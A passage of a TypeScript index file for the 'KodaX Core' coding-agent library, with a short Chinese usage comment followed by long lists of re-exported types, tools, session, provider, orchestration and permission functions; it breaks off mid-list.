/**
 * KodaX Core
 *
 * 极致轻量化 Coding Agent Core 层
 * 可作为独立库使用，零 UI 依赖
 *
 * @example
 * ```typescript
 * import { runKodaX } from 'kodax/core';
 *
 * const result = await runKodaX(
 *   {
 *     provider: 'anthropic',
 *     context: {
 *       gitRoot: '/repo',
 *       executionCwd: '/repo/packages/app',
 *     },
 *     events: {},
 *   },
  *   "创建一个 HTTP 服务器"
 * );
 * ```
 */

// ============== Re-export from @kodax-ai/llm ==============
// AI types are re-exported for backward compatibility
// New code should import directly from @kodax-ai/llm

export { readClientItemRange } from './client-item-reader.js';
export { assertScriptExecutorAvailable, assertWorkModeAvailable, migrateLegacyWorkMode, resolveToolMode, resolveWorkMode } from './work-mode.js';

export type {
  KodaXImageBlock,
  KodaXContentBlock,
  KodaXTextBlock,
  KodaXToolUseBlock,
  KodaXToolResultBlock,
  KodaXTaskResultMetadata,
  KodaXTaskResultSource,
  KodaXThinkingBlock,
  KodaXRedactedThinkingBlock,
  KodaXMessage,
  KodaXTokenUsage,
  KodaXStreamResult,
  KodaXToolDefinition,
  KodaXModelDescriptor,
  KodaXProtocolFamily,
  KodaXCustomProviderConfig,
  KodaXProviderConfig,
  KodaXProviderTransport,
  KodaXProviderConversationSemantics,
  KodaXProviderMcpSupport,
  KodaXProviderCapabilityProfile,
  KodaXProviderStreamOptions,
  KodaXReasoningCapability,
  KodaXStableEffortIntent,
  KodaXWireReasoningEffort,
  KodaXReasoningEffortRequest,
  KodaXReasoningEffortPreset,
  KodaXReasoningEffortWireStrategy,
  KodaXThinkingWireStrategy,
  KodaXReasoningProfile,
  KodaXReasoningMode,
  KodaXThinkingDepth,
  KodaXTaskType,
  KodaXExecutionMode,
  KodaXRiskLevel,
  KodaXChildFanoutClass,
  KodaXReviewScale,
  KodaXTaskRoutingDecision,
  KodaXThinkingBudgetMap,
  KodaXTaskBudgetOverrides,
  KodaXReasoningRequest,
  KodaXNormalizedReasoningRequest,
} from '@kodax-ai/llm';

export {
  KodaXError,
  KodaXProviderError,
  KodaXRateLimitError,
} from '@kodax-ai/llm';

export {
  createOutputSegmentProjection,
  effectiveOutputSegmentText,
  reduceOutputSegmentProjection,
  type KodaXOutputSegmentActiveState,
  type KodaXOutputSegmentDelta,
  type KodaXOutputSegmentMode,
  type KodaXOutputSegmentProjection,
  type KodaXOutputSegmentProjectionEvent,
  type KodaXOutputSegmentProjectionResult,
  type KodaXOutputSegmentStarted,
} from './output-segments.js';

export {
  awaitLatestCodingMemoryReviewDrain,
  deriveCodingMemoryReviewIdentities,
  drainCodingMemoryReviewInbox,
} from './memory-runtime.js';
export { awaitNoteWork } from './memory/note-work-queue.js';
export { canonicalMemoryProjectId, deriveCodingMemoryIdentity, deriveCodingMemoryIdentityFromRoot } from './memory/note-identity.js';
export {
  noteStoresFor,
  resolveNotePlace,
  type NotePlace,
} from './memory/note-memory.js';
export {
  createProductionLearningReviewer,
  installProductionLearningReviewer,
  LEARNING_REVIEW_SYSTEM_PROMPT,
  LEARNING_REVIEW_TOOL,
  LEARNING_REVIEW_PROMPT_SHA256,
  LEARNING_REVIEW_SCHEMA_SHA256,
  type CreateProductionLearningReviewerOptions,
} from './learning-reviewer.js';

// ============== Core Types ==============

export type {
  KodaXJsonValue,
  KodaXExtensionSessionRecord,
  KodaXExtensionSessionState,
  KodaXCompactMemoryProgress,
  KodaXCompactMemorySeed,
  KodaXSessionBranchSummaryEntry,
  KodaXSessionCompactionEntry,
  KodaXSessionData,
  KodaXSessionEntry,
  KodaXSessionEntryBase,
  KodaXSessionArtifactLedgerEntry,
  KodaXSessionLabelEntry,
  KodaXSessionLineage,
  KodaXSessionMessageEntry,
  KodaXSessionNavigationOptions,
  KodaXSessionMeta,
  KodaXSessionScope,
  KodaXSessionRuntimeInfo,
  KodaXSessionUiHistoryItem,
  KodaXSessionUiHistoryItemType,
  KodaXSessionUiTextHistoryItem,
  KodaXSessionUiTextHistoryItemType,
  KodaXSessionUiToolCall,
  KodaXSessionUiToolCallStatus,
  KodaXSessionUiToolGroupHistoryItem,
  KodaXSessionWorkspaceKind,
  KodaXEvents,
  KodaXUserInputPromptContext,
  KodaXPromptCacheDiagnosticEvent,
  KodaXWorkflowAgentDigestEvent,
  KodaXContextIdentity,
  KodaXContextCompactionFinishedEvent,
  KodaXCompactionEndResult,
  KodaXCompactionFailureReason,
  KodaXLiveEventMeta,
  KodaXTurnCompletedEvent,
  KodaXTurnDeliveryKind,
  KodaXTurnFailedEvent,
  KodaXTurnStartedEvent,
  WorkflowToolHost,
  WorkflowToolHostResult,
  WorkflowToolHostInlineInput,
  WorkflowToolHostStartResult,
  WorkflowEventCorrelation,
  KodaXWorkflowEventMeta,
  KodaXActivityEventMeta,
  KodaXToolEventMeta,
  KodaXToolSandboxObservationUpdate,
  ProviderRecoveryEvent,
  KodaXSessionOptions,
  KodaXGenerationCheckpoint,
  KodaXContextTokenSnapshot,
  KodaXContextOptions,
  KodaXInterruptedRunEvidence,
  KodaXInterruptedRunOperation,
  KodaXInterruptedRunReply,
  KodaXPreparedShellSandboxInvocation,
  KodaXShellSandboxCleanupResult,
  KodaXShellSandboxProcessControl,
  KodaXShellSandboxBackend,
  KodaXShellSandboxObservation,
  KodaXShellExecutionContract,
  KodaXShellKind,
  KodaXShellProfileMode,
  KodaXShellSandbox,
  KodaXShellSandboxPrepareInput,
  KodaXShellHostExecutionRequest,
  KodaXShellHostExecutionAuthorizer,
  KodaXShellPermissionMode,
  KodaXTrustedTextCommitInput,
  KodaXTrustedTextCommitOutcome,
  KodaXTrustedTextFileSnapshot,
  KodaXTrustedTextMutationHost,
  KodaXTrustedTextToolCall,
  KodaXWorkspaceSandboxRootRegistry,
  KodaXSkillScriptInputFile,
  KodaXSkillScriptOutputFile,
  KodaXSkillScriptRunInput,
  KodaXSkillScriptRunner,
  KodaXMcpTransport,
  KodaXMcpConnectMode,
  KodaXMcpServerConfig,
  KodaXMcpServersConfig,
  KodaXTaskCapabilityHint,
  KodaXTaskVerificationCriterion,
  KodaXRuntimeVerificationContract,
  KodaXSkillInvocationContext,
  KodaXSkillMap,
  KodaXSkillProjectionConfidence,
  KodaXRoleRoundSummary,
  KodaXVerificationScorecard,
  KodaXVerificationScorecardCriterion,
  KodaXBudgetExtensionRequest,
  KodaXManagedBudgetSnapshot,
  KodaXMemoryStrategy,
  KodaXBudgetDisclosureZone,
  KodaXAgentMode,
  KodaXCanonicalAgentMode,
  KodaXAgentProfile,
  KodaXPromptSpec,
  KodaXPromptContextEntry,
  KodaXEffectiveTaskConfig,
  KodaXToolVisibilityMeta,
  KodaXToolVisibilityPolicy,
  KodaXManagedTaskStatusEvent,
  KodaXOptions,
  KodaXWorkMode,
  KodaXToolMode,
  KodaXSandboxOptions,
  KodaXCompactionOverride,
  KodaXSelfManualConfig,
  KodaXSkillDynamicContextPolicy,
  KodaXSkillExecutionPolicy,
  KodaXResult,
  KodaXWrittenFile,
  KodaXExecutionFailure,
  KodaXSessionControl,
  KodaXSessionMutators,
  KodaXTaskSurface,
  KodaXTaskStatus,
  KodaXTaskRole,
  KodaXTaskContract,
  KodaXTaskRoleAssignment,
  KodaXTaskWorkItem,
  KodaXTaskEvidenceArtifact,
  KodaXFileInputArtifact,
  KodaXImageInputArtifact,
  KodaXImageMediaType,
  KodaXInputArtifact,
  KodaXInputArtifactSource,
  KodaXVideoInputArtifact,
  KodaXVideoMediaType,
  KodaXTaskEvidenceEntry,
  KodaXTaskEvidenceBundle,
  KodaXTaskToolPolicy,
  KodaXChildContextBundle,
  KodaXChildAgentResult,
  KodaXParentReductionContract,
  KodaXTaskVerificationContract,
  KodaXOrchestrationVerdict,
  KodaXManagedTask,
  KodaXManagedTaskRuntimeState,
  KodaXSessionStorage,
  KodaXSessionTreeNode,
  KodaXToolExecutionContext,
  AskUserAnswer,
  AskUserUnanswered,
  AskUserCustomInputAnswer,
  AskUserQuestionOptions,
  AskUserQuestionItem,
  AskUserMultiOptions,
  AskUserSelectionAnswer,
  KodaXProviderPolicyHints,
  KodaXRepoIntelligenceCapability,
  KodaXRepoIntelligenceMode,
  KodaXRepoIntelligenceResolvedMode,
  KodaXRepoIntelligenceTraceEvent,
  KodaXRepoIntelligenceTrace,
  TodoStatus,
  TodoItem,
  TodoList,
  SessionErrorMetadata,
} from './types.js';

export {
  assertTrustedTextMutationPolicy,
  isSameFilesystemPath,
  KodaXTrustedTextMutationError,
  sessionReadOnlyRootRefusal,
  targetsProtectedPath,
} from './trusted-text-mutation.js';
export type {
  KodaXTrustedTextCommitUncertainReceipt,
  KodaXTrustedTextMutationErrorCode,
} from './trusted-text-mutation.js';

export { normalizeKodaXAgentMode, KODAX_TOOL_MODES, KODAX_WORK_MODES } from './types.js';
export { parseGenerationCheckpoint, loadGenerationCheckpoint } from './generation-checkpoint.js';
/** @deprecated Sandbox environment pass lists are inert since 0.7.96. */
export { parseSandboxEnvironmentPass } from './shell-execution/environment.js';
export {
  parseBareInlineSlashReferences,
  parseInlineSkillReferences,
  uniqueBareInlineSlashNames,
  uniqueInlineSkillNames,
  type InlineSkillReference,
} from './skill-references.js';
export {
  normalizeShellExecutionContract,
  shellExecutionContractFingerprint,
} from './shell-execution/contract.js';
export { clearShellExecutionEnvironmentCache } from './shell-execution/resolver.js';

// ============== Core Errors ==============

export {
  KodaXToolError,
  KodaXSessionError,
  KodaXTerminalError,
} from './errors.js';

// ============== Media / Input Artifacts ==============

export * from './media/index.js';

// ============== Error Classification ==============

export {
  classifyError,
  ErrorCategory,
} from './error-classification.js';

export type {
  ErrorClassification,
} from './error-classification.js';

// ============== Constants ==============

export {
  KODAX_MAX_TOKENS,
  KODAX_DEFAULT_TIMEOUT,
  KODAX_HARD_TIMEOUT,
  KODAX_MAX_BASH_TIMEOUT_SECONDS,
  KODAX_MAX_RETRIES,
  KODAX_RETRY_BASE_DELAY,
  KODAX_MAX_INCOMPLETE_RETRIES,
  KODAX_STAGGER_DELAY,
  KODAX_API_MIN_INTERVAL,
  PROMISE_PATTERN,
  CANCELLED_TOOL_RESULT_PREFIX,
  CANCELLED_TOOL_RESULT_MESSAGE,
  approvalUnavailableToolResult,
  approvalMissingToolResult,
} from './constants.js';
export { allowAll } from './agent-runtime/permission-gate.js';

// ============== Provider (re-export from @kodax-ai/llm) ==============

export {
  KodaXBaseProvider,
  KodaXAnthropicCompatProvider,
  KodaXOpenAICompatProvider,
  KODAX_PROVIDERS,
  KODAX_PROVIDER_SNAPSHOTS,
  KODAX_DEFAULT_PROVIDER,
  getProvider,
  getProviderConfiguredCapabilityProfile,
  getProviderConfiguredReasoningCapability,
  isProviderConfigured,
  getProviderModel,
  getProviderModels,
  getProviderList,
  isProviderName,
  createCustomProvider,
  validateCustomProviderConfig,
  registerCustomProviders,
  getCustomProvider,
  isCustomProviderName,
  getCustomProviderNames,
  getCustomProviderList,
  getCustomProviderModels,
  registerModelProvider,
  getRuntimeModelProvider,
  isRuntimeModelProviderName,
  getRuntimeModelProviderNames,
  clearRuntimeModelProviders,
  resolveProvider,
  isKnownProvider,
  getAvailableProviderNames,
  // v0.7.43 SDK model-capability exposure (no API key required).
  getProviderModelDescriptors,
  getModelCapabilities,
  listBuiltinModelCapabilities,
  getCustomProviderModelDescriptors,
  getCustomModelCapabilities,
  listCustomProviderModelCapabilities,
  resolveProviderModelDescriptors,
  resolveModelCapabilities,
  listAllModelCapabilities,
} from './providers/index.js';
export type { ProviderName, KodaXModelCapabilities } from './providers/index.js';

// ============== Tools ==============
export { executeManagedProcess } from './extensions/managed-process.js';
export type { ManagedProcessInput } from './extensions/managed-process.js';

export {
  type ToolResult,
  type ToolHandlerReturn,
  type KodaXHandoffRequest,
  type StructuredToolResult,
  isStructuredToolResult,
  type ToolHandler,
  type ToolReviewContext,
  type ToolReviewDescriber,
  type ToolRegistry,
  type ToolSideEffect,
  type LocalToolDefinition,
  type RegisteredToolDefinition,
  type ToolDefinitionSource,
  type ToolRegistrationOptions,
  type RuntimeRemoteToolContract,
  type RuntimeRemoteToolContext,
  type RuntimeRemoteToolDecision,
  type RuntimeRemoteWorkspaceBroker,
  type KodaXRetrievalToolName,
  type KodaXRetrievalScope,
  type KodaXRetrievalTrust,
  type KodaXRetrievalFreshness,
  type KodaXRetrievalArtifact,
  type KodaXRetrievalItem,
  type KodaXRetrievalResult,
  KODAX_TOOLS,
  registerTool,
  getTool,
  getToolDefinition,
  resolveToolBridgeTarget,
  getRegisteredToolDefinition,
  getToolRegistrations,
  getBuiltinToolDefinition,
  getBuiltinRegisteredToolDefinition,
  createBuiltinToolDefinition,
  listBuiltinToolDefinitions,
  getAllRegisteredTools,
  isToolPlanModeAllowed,
  isToolFileMutation,
  isToolNetworkRead,
  isToolMutation,
  getRequiredToolParams,
  listTools,
  listToolDefinitions,
  executeTool,
  executeToolStructured,
  toolRead,
  toolWrite,
  toolEdit,
  toolInsertAfterAnchor,
  toolBash,
  toolBashStructured,
  type BashToolMetadata,
  readBashCaptureArtifact,
  toolGlob,
  toolGrep,
  toolUndo,
  toolAskUserQuestion,
  toolRepoOverview,
  toolChangedScope,
  toolChangedDiff,
  toolModuleContext,
  toolSymbolContext,
  toolProcessContext,
  toolImpactEstimate,
  toolWebSearch,
  toolWebFetch,
  toolWebFetchStructured,
  type WebFetchToolMetadata,
  toolCodeSearch,
  toolSemanticLookup,
  stripHtmlToText,
  extractHtmlTitle,
  renderRetrievalResult,
  finalizeRetrievalResult,
  convertProviderSearchResults,
  convertCapabilityReadResult,
  BASH_CAPTURE_SUBDIR,
  DEFAULT_TOOL_OUTPUT_MAX_BYTES,
  DEFAULT_TOOL_OUTPUT_MAX_LINES,
  READ_DEFAULT_LIMIT,
  READ_PREFLIGHT_SIZE_BYTES,
  READ_MAX_LINE_CHARS,
  formatSize,
  truncateHead,
  truncateTail,
  truncateLine,
  persistToolOutput,
  resolveBashCaptureDir,
  resolveToolOutputDir,
  cleanupExpiredToolOutputs,
  inspectToolOutputStorage,
  cleanupUnreferencedToolOutputs,
  maybeRunReferenceAwareToolOutputGc,
  maybeRunToolOutputGc,
  applyToolResultGuardrail,
  getToolResultPolicy,
  ToolResultBatchCapacityError,
  buildToolResultBudget,
  buildToolResultBudgetFromUsage,
  clampToolResultPolicyToBudget,
  inspectEditFailure,
  parseEditToolError,
  proposeFileChange,
  isReadOnlyMcpCall,
} from './tools/index.js';

export type {
  BashCaptureArtifactReadResult,
  EditRecoveryDiagnostic,
  EditToolErrorCode,
  GuardedToolResultBatch,
  ProposedFileChange,
  ToolResultBatchDebt,
  ToolResultBatchEntry,
  ToolResultBudget,
  ToolResultBudgetReason,
  ToolResultBudgetUsageInput,
  ToolResultCapacity,
  ToolOutputGcResult,
  ToolOutputStorageUsage,
} from './tools/index.js';

export {
  listRunScopedTools,
  runScopedToolMap,
  lookupRunScopedTool,
  runScopedToolForReview,
  toModelToolDefinition,
  executeRunScopedTool,
} from './agent-runtime/run-scoped-tools.js';
export type { RunScopedToolControl, RunScopedToolDefinition } from './extensions/runtime-contract.js';
export { parseScriptInvocationInput, runToolInvocation } from './agent-runtime/tool-invocation.js';
// ============== Repo Intelligence ==============

export type {
  RepoAreaKind,
  ChangedFileStatus,
  RepoAreaOverview,
  RepoOverview,
  ChangedScopeAreaSummary,
  ChangedFileEntry,
  ChangedScopeReport,
} from './repo-intelligence/index.js';

export {
  buildRepoOverview,
  getRepoOverview,
  buildRepoIntelligenceContext,
  renderRepoOverview,
  analyzeChangedScope,
  classifyFileCategory,
  renderChangedScope,
} from './repo-intelligence/index.js';

export type {
  RepoLanguageId,
  LanguageCapabilityTier,
  RepoLanguageSupport,
  RepoSymbolKind,
  RepoSymbolReference,
  RepoSymbolRecord,
  ModuleCapsule,
  ProcessStep,
  ProcessCapsule,
  RepoIntelligenceIndex,
  ModuleContextResult,
  SymbolContextResult,
  ProcessContextResult,
  ImpactEstimateResult,
} from './repo-intelligence/semantic-types.js';

export type {
  KodaXRepoRoutingSignals,
} from './types.js';

export {
  buildRepoIntelligenceIndex,
  getRepoIntelligenceIndex,
  getRepoRoutingSignals,
  getModuleContext,
  getSymbolContext,
  getProcessContext,
  getImpactEstimate,
  prewarmRepoIntelligenceCaches,
  inspectRepoIntelligenceProject,
  prepareRepoIntelligenceProject,
} from './repo-intelligence/runtime.js';

export type {
  RepoIntelligenceRuntimeInspection,
} from './repo-intelligence/runtime.js';

export {
  resolveRepoIntelligenceRuntimeConfig,
  resolveRepoIntelligenceMode,
  inspectRepoIntelligenceRuntime,
} from './repo-intelligence/runtime.js';

export {
  renderModuleContext,
  renderSymbolContext,
  renderProcessContext,
  renderImpactEstimate,
} from './repo-intelligence/semantic-render.js';

export { createRepoIntelSupervisor, repoIntelEngineProtocolProblem } from './repo-intelligence/engine/supervisor.js';
export type {
  RepoIntelEngineLaunch,
  RepoIntelEngineState,
  RepoIntelQuery,
  RepoIntelSupervisor,
  RepoIntelSupervisorOptions,
  RepoIntelSupervisorStatus,
} from './repo-intelligence/engine/supervisor.js';
export { connectRepoIntelEngine } from './repo-intelligence/engine/connection.js';
export type { RepoIntelEngineConnection } from './repo-intelligence/engine/connection.js';

// ============== Prompts ==============

export {
  buildCapabilityContextSections,
  PROMPT_SECTION_REGISTRY,
  buildPromptSnapshot,
  createPromptSection,
  orderPromptSections,
  renderPromptSections,
} from './prompts/index.js';

export { PROMPT_SPEC_TEXT_LIMIT, assertKodaXPromptSpec, assertPromptSpecOnManagedRun } from './prompts/prompt-spec.js';
export {
  NEXT_STEP_SUGGESTION_PROMPT,
  SESSION_TITLE_CONVERSATION_LEAD,
  SESSION_TITLE_FIRST_TURN_LEAD,
  SESSION_TITLE_SYSTEM_PROMPT,
} from './prompts/session-assist.js';
export type {
  KodaXPromptSectionSlot,
  KodaXPromptSectionStability,
  KodaXPromptSectionDefinition,
  KodaXPromptSection,
  KodaXPromptSnapshotMetadata,
  KodaXPromptSnapshot,
} from './prompts/index.js';

// ============== Session ==============

export { runInSessionScope } from './run-scoped-config.js';
export {
  generateSessionId,
  extractTitleFromMessages,
  appendSessionLineageLabel,
  applySessionCompaction,
  archiveOldIslands,
  buildSessionTree,
  countActiveLineageMessages,
  createSessionLineage,
  forkSessionLineage,
  getSessionLineagePath,
  getSessionMessagesFromLineage,
  resolveSessionLineageTarget,
  findPreviousUserEntryId,
  rewindSessionLineage,
  setSessionLineageActiveEntry,
} from './session.js';

// ============== Message Processing ==============

export {
  extractArtifactLedger,
  mergeArtifactLedger,
  type CompactionAnchor,
  type CompactionUpdate,
  checkIncompleteToolCalls,
} from './messages.js';

export {
  buildPromptMessageContent,
  extractComparableUserMessageText,
  extractPromptComparableText,
} from './input-artifacts.js';

// ============== Tokenizer ==============

export {
  estimateTokens,
  countTokens,
} from './tokenizer.js';

export {
  createRuntimeContextBudgetSnapshot,
  estimateToolSchemaTokens,
} from './agent-runtime/context-budget.js';
export type {
  RuntimeContextBudgetBreakdown,
  RuntimeContextBudgetRecommendation,
  RuntimeContextBudgetSnapshot,
  RuntimeContextBudgetSnapshotInput,
  RuntimeContextOptimizationProfile,
  RuntimeContextPressure,
} from './agent-runtime/context-budget.js';

export {
  ALWAYS_RESIDENT_TOOL_NAMES,
  planToolExposure,
} from './agent-runtime/tool-exposure-planner.js';
export type {
  RuntimeToolExposureDecision,
  RuntimeToolExposureMode,
  RuntimeToolExposurePlan,
  RuntimeToolExposurePlanInput,
  RuntimeToolExposureReason,
} from './agent-runtime/tool-exposure-planner.js';

export {
  consumeCompactionCooldown,
  createCompactionAntiThrashState,
  recordCompactionSavings,
  shouldSkipLlmCompaction,
} from './agent-runtime/middleware/compaction-pressure.js';
export type {
  CompactionAntiThrashConfig,
  CompactionAntiThrashState,
  CompactionSavingsDecision,
  CompactionSavingsSample,
  CompactionSkipReason,
  RuntimeCompactionSkippedEvent,
} from './agent-runtime/middleware/compaction-pressure.js';

export {
  buildToolSearchIndex,
  parseToolSearchQuery,
  searchToolIndex,
} from './tools/tool-search-index.js';
export type {
  ToolSearchIndex,
  ToolSearchIndexEntry,
  ToolSearchIndexOptions,
  ToolSearchQueryParts,
  ToolSearchResult,
} from './tools/tool-search-index.js';

// ============== Agent ==============

export { runKodaX } from './task-engine.js';
export { describeFailureCause } from './execution-failure.js';
export { checkPromiseSignal } from './agent.js';

// v0.7.42 — non-blocking SDK entry (closes gap 6 reported by KodaX Space).
// `startKodaX` returns a `RunningSession` handle so embedders can flip
// provider/model/reasoning mid-run and abort cooperatively without
// forging an external AbortSignal. See `./running-session.ts`.
export { startKodaX, createSessionControl } from './running-session.js';
export type { RunningSession } from './running-session.js';

// CAP-002: extracted from agent.ts to agent-runtime/ in FEATURE_100 P2.
// v0.7.35.1 FEATURE_142 Batch D: uplifted to @kodax-ai/agent/runtime-middleware/.
// Re-exported here so SDK consumers via `@kodax-ai/coding` see no API break.
export {
  cleanupIncompleteToolCalls,
  validateAndFixToolHistory,
} from '@kodax-ai/agent';

// v0.7.35.1 FEATURE_142 (B-R1): coding-flavored compaction summary
// prompts moved here from @kodax-ai/agent. Coding callers pass
// these explicitly to preserve byte-equivalent v0.7.35 prompt behavior;
// session-lineage now ships a neutral `DEFAULT_SUMMARY_PROMPT` as
// fallback for generic / non-coding consumers.
export {
  CODING_SUMMARY_PROMPT,
  CODING_UPDATE_SUMMARY_PROMPT,
} from './agent-runtime/coding-compaction-prompts.js';
export { applyPostCompactAttachments } from './agent-runtime/middleware/post-compact-attachments.js';

export {
  CODING_INVARIANTS,
  boundedRevise,
  budgetCeiling,
  registerCodingInvariants,
  resolveToolCapability,
  toolPermission,
} from './agent-runtime/invariants/index.js';

// FEATURE_093 (v0.7.24): KodaXClient imported directly from client.ts to
// avoid re-creating the agent ↔ client cycle at the barrel.
export { KodaXClient } from './client.js';

export {
  runManagedTask,
} from './task-engine.js';
export {
  MAX_SESSION_WARMERS,
  cancelPromptCacheWarming,
  clearLastSessionModelRequest,
  peekLastSessionModelRequest,
  stopPromptCacheWarming,
  takeLastSessionModelRequest,
  type RecordedSessionModelRequest,
} from './agent-runtime/prompt-cache-warmer.js';

export type {
  CapabilityKind,
  CapabilityResult,
  CapabilityProvider,
  CapabilitySearchFailure,
  CapabilitySearchFreshness,
  CapabilitySearchOptions,
  CapabilitySearchSnapshot,
  ModelProviderRegistration,
  ExtensionCommandDefinition,
  ExtensionCommandContext,
  ExtensionCommandInvocation,
  ExtensionCommandResult,
  ExtensionContributionSource,
  ExtensionLoadSource,
  ExtensionLogger,
  ExtensionActorIdentity,
  ExtensionPathReadHookContext,
  ExtensionToolAfterHookContext,
  ExtensionToolAfterResult,
  ExtensionToolBeforeAsk,
  ExtensionToolBeforeHandoff,
  ExtensionToolBeforeHookContext,
  ExtensionEventMap,
  ExtensionHookMap,
  ExtensionRuntimeController,
  LoadedExtensionDiagnostic,
  RegisteredCapabilityProviderDiagnostic,
  RegisteredCommandDiagnostic,
  RegisteredHookDiagnostic,
  RegisteredToolDiagnostic,
  ExtensionFailureStage,
  ExtensionFailureDiagnostic,
  ExtensionRuntimeDiagnostics,
  KodaXExtensionAPI,
  KodaXExtensionActivationResult,
  KodaXExtensionModule,
  OfficialSandboxMode,
  OfficialSandboxOptions,
  BoundExtensionRuntimeController,
  CapabilityRuntimeContract,
  ExtensionDiscoveryResult,
  ExtensionDiscoverySkipReason,
  ExtensionRuntimeContract,
  ExtensionExecutionScope,
  ExtensionCapabilityProvider,
  RuntimeDefaultsSnapshot,
  SkippedExtensionDiscoveryEntry,
} from './extensions/index.js';

export {
  CombinedExtensionRuntime,
  KodaXExtensionRuntime,
  combineExtensionRuntimes,
  createExtensionRuntime,
  setActiveExtensionRuntime,
  getActiveExtensionRuntime,
  withExtensionRuntimeContext,
  PATH_READ_HOOK_TIMEOUT_MS,
  TOOL_AFTER_HOOK_TIMEOUT_MS,
  runActivePathReadHook,
  runActiveToolAfterHook,
  type ToolAfterHookOutcome,
  isExtensionToolBeforeAsk,
  isExtensionToolBeforeHandoff,
  registerConfiguredMcpCapabilityProvider,
  replaceConfiguredMcpCapabilityProvider,
  buildMcpReverseCapabilities,
  mcpRootsFromWorkspace,
  type McpReverseWorkspace,
  registerOfficialSandboxExtension,
  dedupeExtensionPathsByEntrypoint,
  discoverDefaultExtensions,
  discoverExtensionsInDirectory,
  discoverExtensionsInDirectoryDetailed,
  excludeExtensionPathsByEntrypoint,
  getDefaultExtensionDirectory,
  isSupportedExtensionModulePath,
  resolveExtensionEntrypoint,
} from './extensions/index.js';

// ============== Orchestration ==============
export {
  runOrchestration,
  createKodaXTaskRunner,
} from './orchestration.js';

export type {
  OrchestrationTaskExecution,
  OrchestrationTaskStatus,
  OrchestrationTaskBudget,
  OrchestrationArtifact,
  OrchestrationWorkerSpec,
  OrchestrationWorkerResult,
  OrchestrationCompletedTask,
  OrchestrationTaskContext,
  OrchestrationWorkerRunner,
  OrchestrationTraceEvent,
  OrchestrationRunEvents,
  OrchestrationRunOptions,
  OrchestrationRunResult,
  KodaXAgentWorkerSpec,
  CreateKodaXTaskRunnerOptions,
} from './orchestration.js';

// ============== Parallel Dispatch ==============
export {
  isParallelDispatchDirective,
  formatParallelDispatchResult,
  validateSubtaskIndependence,
} from './parallel-dispatch.js';

export type {
  ParallelSubtask,
  ParallelDispatchDirective,
  ParallelDispatchResult,
} from './parallel-dispatch.js';

// ============== Reasoning ==============
export {
  KODAX_STABLE_EFFORT_INTENTS,
  normalizeReasoningEffortValue,
  mapLegacyReasoningModeToEffortIntent,
  effortToLegacyReasoningMode,
  parseReasoningEffortEnv,
  resolveReasoningEffort,
  resolveReasoningEffortForModelSwitch,
  // FEATURE_222 (R6): canonical host-facing wire-effort resolver — re-exported
  // so it reaches the root '@kodax-ai/kodax' barrel (which re-exports coding),
  // not only the '@kodax-ai/kodax/llm' subpath.
  resolveWireEffort,
} from '@kodax-ai/llm';
export type { ResolveWireEffortInput, ResolvedWireEffort } from '@kodax-ai/llm';

// FEATURE_275 (v0.7.77): host-opt-in selector for sparse governed
// memory interventions. The normal coding runtime remains provider-neutral.
export {
  createCodingMemoryInterventionRunner,
  MEMORY_INTERVENTION_SELECTOR_SHA256,
  MEMORY_INTERVENTION_SELECTOR_PROMPT,
} from './memory/intervention-selector.js';
export type {
  CodingMemoryInterventionRunnerOptions,
} from './memory/intervention-selector.js';

export {
  KODAX_REASONING_MODE_SEQUENCE,
  resolveReasoningMode,
  reasoningModeToDepth,
  inferTaskType,
  buildFallbackRoutingDecision,
  buildProviderPolicyHintsForDecision,
  createReasoningPlan,
} from './reasoning.js';

export type {
  KodaXProviderCapabilitySnapshot,
  KodaXProviderPolicyDecision,
  KodaXProviderPolicyIssue,
  KodaXProviderPolicyIssueSeverity,
  KodaXProviderSourceKind,
} from './provider-policy.js';

export {
  buildProviderCapabilitySnapshot,
  buildProviderPolicyPromptNotes,
  evaluateProviderPolicy,
} from './provider-policy.js';

// Client alias
export { KodaXClient as Client } from './client.js';

// ============== Permissions ==============
export {
  classifyBashCommand,
  createBashClassifierConfig,
  DEFAULT_SAFE_PATTERNS,
  DEFAULT_DANGEROUS_PATTERNS,
} from './permissions/bash-classifier.js';
export type {
  BashRiskLevel,
  BashClassificationResult,
  BashClassifierConfig,
} from './permissions/bash-classifier.js';

export {
  createDenialTracker,
  recordDenial,
  isDeniedRecently,
  getDenialContext,
  computeInputSignature,
} from './permissions/denial-tracker.js';
export type { DenialRecord, DenialTracker } from './permissions/denial-tracker.js';

// ============== Context Loaders ==============

export {
  loadAgentsFiles,
  loadInstructionFiles,
  clearAgentsLoaderCache,
  formatAgentsForPrompt,
  getKodaxGlobalDir,
} from './context/agents-loader.js';
export type { RuleDiagnostic, RuleDiagnosticCode } from './context/rules-loader.js';

export type {
  AgentsFile,
  InstructionFile,
  LoadAgentsOptions,
} from './context/agents-loader.js';

// ============== Resilience (Feature 045) ==============
export type {
  ResilienceErrorClass,
  FailureStage,
  RecoveryAction,
  RecoveryLadderStep,
  ResilienceClassification,
  ProviderExecutionState,
  RecoveryDecision,
  RecoveryResult,
  ProviderResilienceConfig,
  ProviderResiliencePolicy,
} from './resilience/types.js';

export type {
  KodaXLlmTimeoutConfig,
  KodaXWorkflowTimeoutConfig,
  KodaXTimeoutConfig,
} from './timeouts.js';

export {
  timeoutSecToMs,
  parseTimeoutSecEnvMs,
  providerResilienceConfigFromTimeouts,
} from './timeouts.js';

export {
  DEFAULT_RESILIENCE_CONFIG,
  resolveResilienceConfig,
} from './resilience/config.js';

export {
  classifyResilienceError,
  isSessionRecoveryCandidateError,
} from './resilience/classifier.js';
export { isHistoryRejected } from './resilience/history-rejection.js';

export {
  StableBoundaryTracker,
} from './resilience/stable-boundary.js';

export {
  ProviderRecoveryCoordinator,
} from './resilience/recovery-coordinator.js';

export {
  reconstructMessagesWithToolGuard,
} from './resilience/tool-guard.js';

// ============== Extension Helpers ==============
export { exec, webhook } from './extensions/helpers.js';

// ============== Layer A Primitives (FEATURE_080 + FEATURE_081, v0.7.23, @experimental) ==============
// History: extracted to @kodax-ai/core in FEATURE_082 (v0.7.24); merged back
// into @kodax-ai/agent in v0.7.35.1 FEATURE_142 (single-consumer rule). These
// barrel re-exports preserve the batteries-included shape of @kodax-ai/coding
// — not a deprecation shim, they stay permanently.
//
// The Option-Y dog-food registers the default coding dispatcher as a side
// effect of importing `./coding-preset.js`.

export type {
  Agent,
  AgentMessage,
  AgentReasoningProfile,
  AgentTool,
  Guardrail,
  Handoff,
  ReasoningDepth,
  InMemorySessionOptions,
  MessageEntry,
  Session,
  SessionEntry,
  SessionExtension,
  SessionForkOptions,
  CompactionContext,
  CompactionEntry,
  CompactionEntryPayload,
  CompactionPolicy,
  DefaultSummaryCompactionOptions,
  PresetDispatcher,
